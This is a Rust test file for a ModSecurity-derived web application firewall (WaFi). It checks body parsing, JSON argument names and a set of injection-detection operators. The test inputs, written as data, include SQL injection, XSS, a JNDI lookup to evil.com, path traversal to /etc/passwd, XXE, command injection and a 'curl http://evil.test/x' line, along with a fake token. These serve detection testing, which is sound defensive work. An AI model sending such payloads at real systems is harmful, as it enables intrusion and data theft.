//! Behaviour WaFi added or changed in its copy of the engine (README.md):
//! REQBODY_PROCESSOR at header time, `ctl:requestBodyProcessor` taking effect
//! at once, `SecRequestBodyVariable`, `SecJsonArgNames` and
//! `SecRequestBodyUnknownArgs`.

use wafi_modsec::ModSecurity;

/// Run one request through `rules`; the IDs that matched.
fn run(rules: &str, content_type: Option<&str>, body: &str) -> Vec<String> {
    let m = ModSecurity::from_string(&format!(
        "SecRuleEngine On\nSecRequestBodyAccess On\n{rules}"
    ))
    .expect("rules load");
    let mut tx = m.new_transaction();
    tx.process_uri("/submit", "POST", "HTTP/1.1").unwrap();
    tx.add_request_header("Host", "example.com").unwrap();
    if let Some(ct) = content_type {
        tx.add_request_header("Content-Type", ct).unwrap();
    }
    tx.add_request_header("Content-Length", &body.len().to_string())
        .unwrap();
    tx.process_request_headers().unwrap();
    tx.append_request_body(body.as_bytes()).unwrap();
    tx.process_request_body().unwrap();
    tx.matched_rules().to_vec()
}

fn has(ids: &[String], id: &str) -> bool {
    ids.iter().any(|i| i == id)
}

#[test]
fn body_processor_is_known_in_phase_one() {
    let rules = r#"
        SecRule REQBODY_PROCESSOR "@streq MULTIPART" "id:1,phase:1,pass,log"
        SecRule REQBODY_PROCESSOR "@streq URLENCODED" "id:2,phase:1,pass,log"
    "#;
    let multipart = run(rules, Some("multipart/form-data; boundary=x"), "--x--\r\n");
    assert!(has(&multipart, "1") && !has(&multipart, "2"));
    let form = run(rules, Some("application/x-www-form-urlencoded"), "a=b");
    assert!(has(&form, "2") && !has(&form, "1"));
    assert!(run(rules, Some("application/json"), "{}").is_empty());
}

#[test]
fn ctl_request_body_processor_is_visible_to_later_rules() {
    let rules = r#"
        SecRule REQUEST_HEADERS:Content-Type "@beginsWith text/json" "id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=JSON"
        SecRule REQBODY_PROCESSOR "@streq JSON" "id:2,phase:1,pass,log"
    "#;
    assert!(has(&run(rules, Some("text/json"), "{}"), "2"));
    assert!(!has(&run(rules, Some("text/plain"), "x"), "2"));
}

#[test]
fn request_body_variable_modes() {
    let probe = r#"SecRule REQUEST_BODY "@contains secret" "id:9,phase:2,pass,log""#;
    let force = r#"SecRule REQBODY_PROCESSOR "!@rx (?:URLENCODED|MULTIPART|XML|JSON)" "id:8,phase:1,pass,nolog,ctl:forceRequestBodyVariable=On""#;
    let json = r#"{"k":"secret"}"#;
    // Default (Always): the raw body is visible whatever the processor.
    assert!(has(&run(probe, Some("application/json"), json), "9"));

    let v2 = format!("SecRequestBodyVariable Processor\n{probe}");
    assert!(!has(&run(&v2, Some("application/json"), json), "9"));
    assert!(!has(
        &run(&v2, Some("application/xml"), "<a>secret</a>"),
        "9"
    ));
    assert!(has(
        &run(&v2, Some("application/x-www-form-urlencoded"), "k=secret"),
        "9"
    ));
    assert!(!has(&run(&v2, Some("text/plain"), "secret"), "9"));
    let forced = format!("SecRequestBodyVariable Processor\n{force}\n{probe}");
    assert!(has(&run(&forced, Some("text/plain"), "secret"), "9"));
    // Forcing does not apply when a processor ran (as in v2).
    assert!(!has(&run(&forced, Some("application/json"), json), "9"));
}

#[test]
fn json_argument_names() {
    let body = r#"{"a":{"b":1},"r":["x","y"],"m":[{"c":"z"}]}"#;
    let names = |mode: &str| {
        let rules = format!(
            "{mode}\n\
             SecRule ARGS_NAMES \"@streq json.a.b\" \"id:1,phase:2,pass,log\"\n\
             SecRule ARGS_NAMES \"@streq json.r.1\" \"id:2,phase:2,pass,log\"\n\
             SecRule ARGS_NAMES \"@streq a.b\" \"id:3,phase:2,pass,log\"\n\
             SecRule ARGS_NAMES \"@streq r.r\" \"id:4,phase:2,pass,log\"\n\
             SecRule ARGS_NAMES \"@streq m.m.c\" \"id:5,phase:2,pass,log\"\n\
             SecRule ARGS:r.r \"@streq y\" \"id:6,phase:2,pass,log\""
        );
        let mut ids = run(&rules, Some("application/json"), body);
        ids.sort();
        ids
    };
    assert_eq!(names(""), ["1", "2"]);
    assert_eq!(names("SecJsonArgNames V3"), ["1", "2"]);
    assert_eq!(names("SecJsonArgNames V2"), ["3", "4", "5", "6"]);

    let top =
        "SecJsonArgNames V2\nSecRule ARGS_NAMES \"@streq array.array\" \"id:7,phase:2,pass,log\"";
    assert!(has(&run(top, Some("application/json"), r#"["x"]"#), "7"));
}

#[test]
fn unknown_body_arguments() {
    let rules = r#"
        SecRule ARGS:k "@streq secret" "id:1,phase:2,pass,log"
        SecRule ARGS_NAMES "@rx [\n\r]" "id:2,phase:2,pass,log"
        SecRule REQUEST_BODY "@contains secret" "id:3,phase:2,pass,log"
    "#;
    let body = "line one\nk=secret\n";
    // Default (On): a body no processor takes is still parsed as a form,
    // newline and all, so an attack in it reaches the ARGS rules.
    let on = run(rules, Some("text/plain"), body);
    assert!(has(&on, "2") && has(&on, "3"), "{on:?}");
    assert_eq!(
        on,
        run(
            &format!("SecRequestBodyUnknownArgs On\n{rules}"),
            Some("text/plain"),
            body
        )
    );
    assert!(has(&run(rules, Some("text/plain"), "k=secret"), "1"));
    // Off: as libmodsecurity v3, ARGS stays empty; REQUEST_BODY still has it.
    let off = format!("SecRequestBodyUnknownArgs Off\n{rules}");
    assert_eq!(run(&off, Some("text/plain"), body), ["3"]);
    assert_eq!(run(&off, None, "k=secret"), ["3"]);
    // Types with a processor are not affected.
    assert!(has(
        &run(&off, Some("application/x-www-form-urlencoded"), "k=secret"),
        "1"
    ));
}

#[test]
fn unknown_body_json_is_read_as_json() {
    let rules = r#"
        SecRule ARGS:json.k "@streq secret" "id:1,phase:2,pass,log"
        SecRule ARGS_NAMES "@contains {" "id:2,phase:2,pass,log"
        SecRule REQBODY_PROCESSOR "@rx ." "id:3,phase:2,pass,log"
        SecRule REQBODY_ERROR "!@eq 0" "id:4,phase:2,pass,log"
        SecRule REQUEST_BODY "@contains secret" "id:5,phase:2,pass,log"
        SecRule ARGS:k "@streq secret" "id:6,phase:2,pass,log"
        SecRule ARGS:q "@detectSQLi" "id:7,phase:2,pass,log,t:none"
        SecRule ARGS "@detectSQLi" "id:8,phase:2,pass,log,t:none"
    "#;
    let ids = |ct: Option<&str>, body: &str| {
        let mut ids = run(rules, ct, body);
        ids.sort();
        ids
    };
    // One JSON document sent as text/plain or with no type (beacons, CSP
    // reports, bot telemetry) is read as JSON: no fragments of JSON syntax
    // in ARGS, REQBODY_PROCESSOR still empty, no body error, the raw body
    // still in REQUEST_BODY.
    for ct in [
        Some("text/plain;charset=UTF-8"),
        None,
        Some("application/csp-report"),
    ] {
        assert_eq!(
            ids(ct, r#" {"k":"secret","n":[1,{"m":null}]} "#),
            ["1", "5"]
        );
        assert_eq!(ids(ct, r#"[{"k":"secret"}]"#), ["5"]);
    }
    // A form with no type is still a form.
    assert_eq!(ids(None, "k=secret&x=1"), ["5", "6"]);
    // An attack in such a document is inspected: in a value, and with no
    // media type (Rack reads such a POST as a form) in the form arguments
    // of a string (separator, `%` and `+` decoded, escaped quotes skipped)
    let sqli = r#"{"q":"1' UNION SELECT password FROM users--"}"#;
    assert!(ids(Some("text/plain"), sqli).contains(&"8".to_string()));
    assert!(ids(None, sqli).contains(&"8".to_string()));
    let hidden = r#"{"x":"a\"&q=1%27+UNION+SELECT+password+FROM+users--"}"#;
    for ct in [None, Some("")] {
        let got = ids(ct, hidden);
        assert!(got.contains(&"7".to_string()), "{ct:?}: {got:?}");
    }
    let got = ids(None, r#"{"x":"\"&k=secret&"}"#);
    assert!(got.contains(&"6".to_string()), "{got:?}");
    // Under a declared type no framework reads as a form, the string is one
    // value, its fragment's text in it (a rule decoding it sees the attack)
    let got = ids(Some("text/plain"), hidden);
    assert!(!got.contains(&"7".to_string()), "{got:?}");
    let decoding =
        r#"SecRule ARGS:json.x "@detectSQLi" "id:9,phase:2,pass,log,t:none,t:urlDecodeUni""#;
    assert!(has(&run(decoding, Some("text/plain"), hidden), "9"));
    // Not one strict document: a form, as before, without a body error.
    for body in [
        r#"{"k":"secret",}"#,
        r#"{"a":1}&k=secret&b=[1]"#,
        r#"{"k":"secret"/**/}"#,
        r#"{'k':'secret'}"#,
        r#"{"k":"secret"} {}"#,
    ] {
        let got = ids(Some("text/plain"), body);
        assert!(got.contains(&"2".to_string()), "{body}: {got:?}");
        assert!(!got.contains(&"1".to_string()) && !got.contains(&"4".to_string()));
    }
}

#[test]
fn unknown_body_json_over_a_limit_is_read_as_a_form() {
    let probe = r#"
        SecRule ARGS_NAMES "@beginsWith json." "id:1,phase:2,pass,log"
        SecRule ARGS_NAMES "@contains {" "id:2,phase:2,pass,log"
    "#;
    let deep = r#"{"a":{"b":{"c":1}}}"#;
    let wide = r#"{"a":1,"b":2,"c":3}"#;
    let nested = r#"{"a":"x=1&y=2&z=3"}"#;
    // Within the limits: JSON (the strings' form arguments only with no
    // media type)
    for ct in [Some("text/plain"), None] {
        for body in [deep, wide, nested] {
            assert_eq!(run(probe, ct, body), ["1"], "{body}");
        }
    }
    for (limit, body, ct) in [
        ("SecRequestBodyNoFilesLimit 10", deep, Some("text/plain")),
        ("SecRequestBodyJsonDepthLimit 2", deep, Some("text/plain")),
        ("SecArgumentsLimit 2", wide, Some("text/plain")),
        // The string's form arguments count too
        ("SecArgumentsLimit 3", nested, None),
    ] {
        let got = run(&format!("{limit}\n{probe}"), ct, body);
        assert!(has(&got, "2") && !has(&got, "1"), "{limit}: {got:?}");
    }
    assert_eq!(
        run(
            &format!("SecArgumentsLimit 3\n{probe}"),
            Some("text/plain"),
            nested
        ),
        ["1"]
    );
}

#[test]
fn directive_values_are_checked() {
    for bad in [
        "SecRequestBodyVariable Sometimes",
        "SecJsonArgNames V4",
        "SecRequestBodyUnknownArgs Maybe",
    ] {
        assert!(ModSecurity::from_string(bad).is_err(), "{bad}");
    }
    for good in [
        "SecRequestBodyVariable always",
        "SecRequestBodyVariable Processor",
        "SecJsonArgNames v2",
        "SecRequestBodyUnknownArgs off",
    ] {
        assert!(ModSecurity::from_string(good).is_ok(), "{good}");
    }
}

#[test]
fn detect_sqli2_matches_by_tier_and_captures_the_construct() {
    let rules = r#"
        SecRule ARGS:q "@detectSQLi2" "id:1,phase:2,pass,log,capture,setvar:tx.construct=%{tx.0}"
        SecRule ARGS:q "@detectSQLi2 high" "id:2,phase:2,pass,log"
        SecRule ARGS:q "@detectSQLi2 low" "id:3,phase:2,pass,log"
        SecRule TX:construct "@streq sql.union_select" "id:4,phase:2,pass,log"
    "#;
    let matched = |q: &str| run(rules, Some("application/x-www-form-urlencoded"), q);

    let union = matched("q=-1+union+select+1,2");
    assert!(
        ["1", "2", "3", "4"].iter().all(|id| has(&union, id)),
        "{union:?}"
    );
    // A fragment: the default tier takes it, `high` does not.
    let fragment = matched("q=admin'--");
    assert!(has(&fragment, "1") && !has(&fragment, "2") && has(&fragment, "3"));
    let low = matched("q=x'+or+'a");
    assert!(!has(&low, "1") && has(&low, "3"), "{low:?}");
    assert!(matched("q=O'Reilly+and+sons").is_empty());
    // A byte that is not UTF-8 reaches the analyser as itself: 0xA0 separates.
    assert!(has(&matched("q=1%a0OR%a01=1"), "1"));

    assert!(ModSecurity::from_string(r#"SecRule ARGS "@detectSQLi2 loud" "id:9,pass""#).is_err());
}

#[test]
fn semantic_phase_operators_detect_and_capture_constructs() {
    let rules = r#"
        SecRule ARGS:q "@detectXSS2" "id:101,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectLookup" "id:102,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectPath" "id:103,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectRCE" "id:104,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectSSTI" "id:105,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectNoSQL" "id:106,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectSSRF" "id:107,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectXXE" "id:108,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectDeser" "id:112,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectLDAP" "id:113,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectXPath" "id:114,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectCode" "id:115,phase:2,pass,log,capture,setvar:tx.c=%{tx.0}"
        SecRule ARGS:q "@detectSemantic" "id:109,phase:2,pass,log"
        SecRule ARGS:q "@detectSemantic high decode" "id:110,phase:2,pass,log,capture,setvar:tx.lang=%{tx.1},setvar:tx.tier=%{tx.2},setvar:tx.dec=%{tx.3}"
        SecRule ARGS:q "@detectSemantic langs=sql,xss high" "id:111,phase:2,pass,log"
        SecRule ARGS:q "@detectSemantic langs=nosql,!deser" "id:116,phase:2,pass,log"
        SecRule ARGS:q "@detectSemantic langs=nosql" "id:117,phase:2,pass,log"
    "#;
    let matched = |q: &str| run(rules, Some("application/x-www-form-urlencoded"), q);

    assert!(has(&matched("q=%3Cscript%3Ealert(1)%3C/script%3E"), "101"));
    assert!(has(
        &matched("q=%24%7Bjndi%3Aldap%3A//evil.com/a%7D"),
        "102"
    ));
    assert!(has(&matched("q=../../etc/passwd"), "103"));
    assert!(has(&matched("q=127.0.0.1+%26%26+whoami"), "104"));
    assert!(has(&matched("q=%7B%7B7*7%7D%7D"), "105"));
    assert!(has(&matched("q=%7B%22%24ne%22%3A%22%22%7D"), "106"));
    assert!(has(
        &matched("q=http%3A//169.254.169.254/latest/meta-data/"),
        "107"
    ));
    assert!(has(
        &matched(
            "q=%3C!DOCTYPE+x+%5B%3C!ENTITY+a+SYSTEM+%22file%3A///etc/passwd%22%3E%5D%3E%3Cx/%3E"
        ),
        "108"
    ));
    // Phase 4 dedicated operators (#164): Deser, LDAP, XPath, Code.
    assert!(has(
        &matched("q=O%3A8%3A%22stdClass%22%3A1%3A%7Bs%3A1%3A%22a%22%3Bs%3A1%3A%22b%22%3B%7D"),
        "112"
    ));
    assert!(has(
        &matched("q=*%29%28uid%3D*%29%29%28%7C%28uid%3D*"),
        "113"
    ));
    assert!(has(
        &matched("q=x%27%5D+%7C+//password+%7C+//a%5B%27"),
        "114"
    ));
    assert!(has(
        &matched("q=%3C%3Fphp+system%28%27id%27%29%3B+%3F%3E"),
        "115"
    ));

    // Transitional compat (#164): `langs=nosql` includes `deser`, while `langs=nosql,!deser` excludes it.
    let php_deser =
        matched("q=O%3A8%3A%22stdClass%22%3A1%3A%7Bs%3A1%3A%22a%22%3Bs%3A1%3A%22b%22%3B%7D");
    assert!(has(&php_deser, "117") && !has(&php_deser, "116"));

    // Double-URL-encoded XSS: raw @detectSemantic misses it, `decode` catches it.
    let double_xss = matched("q=%25253Cscript%25253Ealert(1)%25253C%25252Fscript%25253E");
    assert!(!has(&double_xss, "109") && has(&double_xss, "110"));

    // Language filter on @detectSemantic: SSRF does not trigger langs=sql,xss.
    let ssrf = matched("q=http%3A//169.254.169.254/latest/meta-data/");
    assert!(has(&ssrf, "109") && !has(&ssrf, "111"));

    // Rich capture groups TX.0..=TX.4 (#167).
    let cap_rules = r#"
        SecRule ARGS:q "@detectSemantic medium decode" "id:201,phase:2,pass,capture"
        SecRule TX:1 "@streq xss" "id:202,phase:2,pass"
        SecRule TX:2 "@streq high" "id:203,phase:2,pass"
        SecRule TX:3 "@streq url" "id:204,phase:2,pass"
        SecRule TX:4 "@contains script" "id:205,phase:2,pass"
    "#;
    let caps = run(
        cap_rules,
        Some("application/x-www-form-urlencoded"),
        "q=%253Cscript%253Ealert(1)%253C%252Fscript%253E",
    );
    assert!(
        has(&caps, "201")
            && has(&caps, "202")
            && has(&caps, "203")
            && has(&caps, "204")
            && has(&caps, "205"),
        "expected TX.1..=TX.4 capture matches, got {caps:?}"
    );

    // Canonical shipped ruleset must compile cleanly (#160).
    let canonical = include_str!("../../../wafi-core/waf/semantic.conf");
    assert!(ModSecurity::from_string(canonical).is_ok());

    // The canonical ruleset denies on a finding, and logs and scores an
    // incomplete inspection without blocking on it alone (#158).
    let canonical_run = |q: &str| {
        run(
            &format!(
                "{canonical}\nSecRule TX:semantic_incomplete \"@streq decode_budget\" \"id:900,phase:2,pass\"\nSecRule TX:inbound_anomaly_score_pl1 \"@eq 3\" \"id:901,phase:2,pass\""
            ),
            Some("application/x-www-form-urlencoded"),
            q,
        )
    };
    let attack = canonical_run("q=%27+UNION+SELECT+password+FROM+users--+");
    assert!(
        has(&attack, "210002") && has(&attack, "210005"),
        "{attack:?}"
    );
    assert!(!has(&attack, "210006"));
    let mut deep = b"lorem ipsum".to_vec();
    for _ in 0..7 {
        deep = deep
            .iter()
            .flat_map(|b| format!("%{b:02x}").into_bytes())
            .collect();
    }
    let incomplete = canonical_run(&format!("q={}", String::from_utf8(deep).unwrap()));
    for id in ["210002", "210006", "900", "901"] {
        assert!(has(&incomplete, id), "{id} in {incomplete:?}");
    }
    assert!(!has(&incomplete, "210005"), "{incomplete:?}");
    assert!(canonical_run("q=hello+world+2026").is_empty());

    // Benign query triggers nothing.
    assert!(matched("q=hello+world+2026").is_empty());

    // Invalid options rejected at load time.
    for bad in [
        r#"SecRule ARGS "@detectXSS2 extreme" "id:1,pass""#,
        r#"SecRule ARGS "@detectSemantic unknownopt" "id:2,pass""#,
        r#"SecRule ARGS "@detectSemantic langs=" "id:3,pass""#,
        r#"SecRule ARGS "@detectSemantic langs=bogus" "id:4,pass""#,
        r#"SecRule RESPONSE_BODY "@detectResponseLeak bogus" "id:5,phase:4,pass""#,
        r#"SecRule RESPONSE_BODY "@detectResponseLeak max_bytes=0" "id:6,phase:4,pass""#,
        r#"SecRule RESPONSE_BODY "@detectResponseLeak max_bytes=2000000" "id:7,phase:4,pass""#,
    ] {
        assert!(ModSecurity::from_string(bad).is_err(), "{bad}");
    }
}

#[test]
fn detect_response_leak_operator_phase4_captures_and_redaction() {
    let rules = r#"
        SecRuleEngine On
        SecResponseBodyAccess On
        SecResponseBodyMimeType text/plain text/html application/json
        SecRule RESPONSE_BODY "@detectResponseLeak medium" "id:301,phase:4,pass,capture"
        SecRule TX:1 "@streq cloud_secret" "id:302,phase:4,pass"
        SecRule TX:2 "@streq high" "id:303,phase:4,pass"
        SecRule TX:3 "@contains ***[redacted]" "id:304,phase:4,pass"
        SecRule TX:3 "@contains 7k9m2p4q8r5s3t6u" "id:305,phase:4,pass"
        SecRule RESPONSE_BODY "@detectResponseLeak medium pii" "id:306,phase:4,pass"
    "#;
    let run_resp = |body: &str| -> Vec<String> {
        let m = ModSecurity::from_string(rules).expect("rules load");
        let mut tx = m.new_transaction();
        tx.process_uri("/api/data", "GET", "HTTP/1.1").unwrap();
        tx.add_request_header("Host", "example.com").unwrap();
        tx.process_request_headers().unwrap();
        tx.process_request_body().unwrap();
        tx.add_response_header("Content-Type", "application/json")
            .unwrap();
        tx.process_response_headers().unwrap();
        tx.append_response_body(body.as_bytes()).unwrap();
        tx.process_response_body().unwrap();
        tx.matched_rules().to_vec()
    };

    // High-entropy GitHub token leaked in response body: detected & redacted in TX.3.
    let secret_hits = run_resp(r#"{"token":"ghp_7k9m2p4q8r5s3t6u1v0w2x4y6z8A9B1C3D5E"}"#);
    assert!(
        has(&secret_hits, "301")
            && has(&secret_hits, "302")
            && has(&secret_hits, "303")
            && has(&secret_hits, "304")
            && !has(&secret_hits, "305"),
        "expected redacted secret capture without raw token, got {secret_hits:?}"
    );

    // PII card triggers only the opt-in `pii` rule (306), not the default rule (301).
    let pii_hits = run_resp(r#"{"credit_card":"4532015112830366"}"#);
    assert!(
        !has(&pii_hits, "301") && has(&pii_hits, "306"),
        "expected opt-in PII only, got {pii_hits:?}"
    );

    // Normal OAuth JWT response triggers nothing.
    let jwt_hits = run_resp(
        r#"{"access_token":"eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjMifQ.sig"}"#,
    );
    assert!(jwt_hits.is_empty(), "JWT must not FP: {jwt_hits:?}");
}

/// [`run`] with values a GraphQL or gRPC guard projected (#151).
fn run_with_values(
    rules: &str,
    content_type: &str,
    body: &str,
    values: &[(&str, &str)],
) -> Vec<String> {
    let m = ModSecurity::from_string(&format!(
        "SecRuleEngine On\nSecRequestBodyAccess On\n{rules}"
    ))
    .expect("rules load");
    let mut tx = m.new_transaction();
    tx.process_uri("/graphql", "POST", "HTTP/1.1").unwrap();
    tx.add_request_header("Host", "example.com").unwrap();
    tx.add_request_header("Content-Type", content_type).unwrap();
    tx.add_request_header("Content-Length", &body.len().to_string())
        .unwrap();
    tx.process_request_headers().unwrap();
    tx.append_request_body(body.as_bytes()).unwrap();
    for (name, value) in values {
        tx.add_protocol_value(name, value).unwrap();
    }
    tx.process_request_body().unwrap();
    tx.matched_rules().to_vec()
}

/// A harmless command in a Markdown code span is logged in a parameter and
/// refused where nobody writes sentences: the path, headers, cookies and names
/// (#177).
#[test]
fn canonical_semantic_rules_accept_markdown_in_parameters_only() {
    let canonical = include_str!("../../../wafi-core/waf/semantic.conf");
    let forced = format!(
        "SecRule REQUEST_HEADERS:Content-Type \"@beginsWith application/json\" \
         \"id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=JSON\"\n{canonical}"
    );
    let prose = "Use `kubectl get pods` to list all pods in the namespace.";
    let send = |uri: &str, header: Option<(&str, &str)>, content_type: &str, body: &str| {
        let m = ModSecurity::from_string(&format!(
            "SecRuleEngine On\nSecRequestBodyAccess On\n{forced}"
        ))
        .unwrap();
        let mut tx = m.new_transaction();
        tx.process_uri(uri, "POST", "HTTP/1.1").unwrap();
        tx.add_request_header("Host", "example.com").unwrap();
        tx.add_request_header("Content-Type", content_type).unwrap();
        if let Some((name, value)) = header {
            tx.add_request_header(name, value).unwrap();
        }
        tx.process_request_headers().unwrap();
        tx.append_request_body(body.as_bytes()).unwrap();
        tx.process_request_body().unwrap();
        tx.matched_rules().to_vec()
    };
    let (form, json) = ("application/x-www-form-urlencoded", "application/json");
    let encoded = prose.replace('`', "%60").replace(' ', "+");
    let accepted = [
        send("/tickets", None, form, &format!("text={encoded}")),
        send("/tickets", None, json, &format!(r#"{{"text":"{prose}"}}"#)),
        send(&format!("/search?q={encoded}"), None, form, ""),
    ];
    for matched in accepted {
        assert!(
            has(&matched, "210002") && !has(&matched, "210004") && !has(&matched, "210005"),
            "logged, not refused: {matched:?}"
        );
    }
    let cookie = format!("note={prose}");
    let refused = [
        (
            send("/tickets", Some(("User-Agent", prose)), form, ""),
            "210004",
        ),
        (
            send(&format!("/{}", prose.replace(' ', "%20")), None, form, ""),
            "210004",
        ),
        (
            send("/tickets", Some(("Cookie", &cookie)), form, ""),
            "210005",
        ),
        (
            send("/tickets", None, form, &format!("{encoded}=1")),
            "210005",
        ),
        (
            send(
                "/tickets",
                None,
                json,
                r#"{"text":"Use `curl http://evil.test/x` to list all pods in the namespace."}"#,
            ),
            "210005",
        ),
    ];
    for (matched, rule) in refused {
        assert!(has(&matched, rule), "{rule}: {matched:?}");
    }
}

/// The values the gateway's GraphQL and gRPC guards extract are rule
/// targets (`GQL_ARGS`, `GQL_VARS`, `GRPC_FIELDS`, #151), keyed by what
/// follows the projection's prefix.
#[test]
fn protocol_values_are_rule_targets() {
    let rules = r#"
        SecRule GQL_ARGS:users.q "@streq a" "id:1,phase:2,pass"
        SecRule GQL_VARS:input:name "@streq b" "id:2,phase:2,pass"
        SecRule GRPC_FIELDS:1:2 "@streq c" "id:3,phase:2,pass"
        SecRule &GQL_ARGS "@eq 2" "id:4,phase:2,pass"
        SecRule GQL_ARGS|GQL_VARS|GRPC_FIELDS "@streq d" "id:5,phase:2,pass,capture,chain"
            SecRule MATCHED_VAR_NAME "@streq GRPC_FIELDS:3" "t:none"
    "#;
    let values = [
        ("GQL_ARG:users.q", "a"),
        ("GQL_ARG:users.r", "x"),
        ("GQL_VAR:input:name", "b"),
        ("GRPC_FIELD:1:2", "c"),
        ("GRPC_FIELD:3", "d"),
    ];
    let matched = run_with_values(rules, "application/json", "{}", &values);
    for id in ["1", "2", "3", "4", "5"] {
        assert!(has(&matched, id), "{id} in {matched:?}");
    }
    assert!(run_with_values(rules, "application/json", "{}", &[]).is_empty());

    // Only the three projections are taken.
    let m = ModSecurity::from_string("SecRuleEngine On").unwrap();
    let mut tx = m.new_transaction();
    assert!(tx.add_protocol_value("ARGS:q", "x").is_err());
}

/// The canonical semantic rules inspect the guards' values as they do
/// parameters: a finding denies; a value padded past a scan window is an
/// incomplete inspection, logged and scored, never a silent pass (#158);
/// GraphQL variables the JSON processor already made ARGS are inspected
/// once.
#[test]
fn canonical_semantic_rules_inspect_protocol_values() {
    let canonical = include_str!("../../../wafi-core/waf/semantic.conf");
    let sqli = "1' UNION SELECT password FROM users--";
    for name in ["GQL_ARG:users.q", "GQL_VAR:q", "GRPC_FIELD:1"] {
        let matched = run_with_values(canonical, "application/graphql", "{ a }", &[(name, sqli)]);
        assert!(
            has(&matched, "210002") && has(&matched, "210005"),
            "{name}: {matched:?}"
        );
    }
    let side: String = "lorem ipsum dolor sit amet "
        .chars()
        .cycle()
        .take(30_000)
        .collect();
    let padded = format!("{side}*)(uid=*))(|(uid=* {side}");
    for name in ["GQL_ARG:users.q", "GQL_VAR:q", "GRPC_FIELD:1"] {
        let matched = run_with_values(
            canonical,
            "application/graphql",
            "{ a }",
            &[(name, &padded)],
        );
        assert!(
            has(&matched, "210002") && has(&matched, "210006") && !has(&matched, "210005"),
            "{name}: {matched:?}"
        );
    }
    let benign = [
        ("GQL_ARG:users.q", "hello world"),
        ("GQL_VAR:q", "2026-12-30"),
        ("GRPC_FIELD:1", "alice@example.com"),
    ];
    assert!(run_with_values(canonical, "application/graphql", "{ a }", &benign).is_empty());

    // A JSON body read by the JSON processor (the forced processor, as
    // engine.conf / CRS set it): its variables are ARGS, so
    // GQL_VARS is not inspected again (the value only GQL_VARS holds here
    // shows it); GQL_ARGS still is.
    let json = format!(
        "SecRule REQUEST_HEADERS:Content-Type \"@beginsWith application/json\" \
         \"id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=JSON\"\n{canonical}"
    );
    let body = r#"{"query":"{ a }","variables":{"q":"hello"}}"#;
    let matched = run_with_values(&json, "application/json", body, &[("GQL_VAR:q", sqli)]);
    assert!(!has(&matched, "210002"), "{matched:?}");
    let matched = run_with_values(&json, "application/json", body, &[("GQL_ARG:a.q", sqli)]);
    assert!(has(&matched, "210005"), "{matched:?}");
    // A JSON body the processor could not read: GQL_VARS is inspected.
    let matched = run_with_values(&json, "application/json", "{", &[("GQL_VAR:q", sqli)]);
    assert!(has(&matched, "210005"), "{matched:?}");

    // Rule 210011: malformed JSON carrying unquoted template/injection syntax
    // sets REQBODY_ERROR=1 and is inspected with all semantic languages on the
    // raw REQUEST_BODY without needing template parsing inside json.rs.
    for malformed in ["{{7*7}}", r#"{"a": {{7*7}}}"#, r#"{"a": ${7*7}}"#] {
        let matched = run(&json, Some("application/json"), malformed);
        assert!(
            has(&matched, "210011") && has(&matched, "210005"),
            "malformed JSON {malformed:?} should match 210011+210005: {matched:?}"
        );
    }
    // Valid JSON has REQBODY_ERROR=0, so rule 210011 does not run.
    let valid = run(&json, Some("application/json"), r#"{"a":"hello world"}"#);
    assert!(
        !has(&valid, "210011") && !has(&valid, "210005"),
        "valid JSON must skip 210011: {valid:?}"
    );
}

#[test]
fn protocol_values_are_probed_by_the_rules_that_read_them() {
    let engine = ModSecurity::from_string(
        r#"
        SecRuleEngine On
        SecRule REQUEST_HEADERS:x-a "@streq 1" "id:1,phase:2,deny,chain"
            SecRule GRPC_FIELDS "@contains bad" "t:none"
        SecRule GRPC_FIELDS "!@rx ^[a-z ]*$" "id:2,phase:2,deny"
        SecRule ARGS "@contains other" "id:3,phase:2,deny"
        "#,
    )
    .unwrap();
    let mut probe = engine.new_transaction();
    let mut could = |value: &str| {
        probe.clear_protocol_values();
        probe.add_protocol_value("GRPC_FIELD:1", value).unwrap();
        probe.protocol_values_could_match()
    };
    assert!(!could("hello"));
    // A chain's later link counts, whatever its first link says.
    assert!(could("very bad"));
    assert!(could("x9"));
    assert!(!could("other"));

    // An operand from the transaction's state cannot be asked by itself.
    let engine = ModSecurity::from_string(
        "SecRuleEngine On\nSecRule GRPC_FIELDS \"@streq %{tx.v}\" \"id:1,phase:2,deny\"",
    )
    .unwrap();
    assert!(engine.new_transaction().protocol_values_could_match());
}
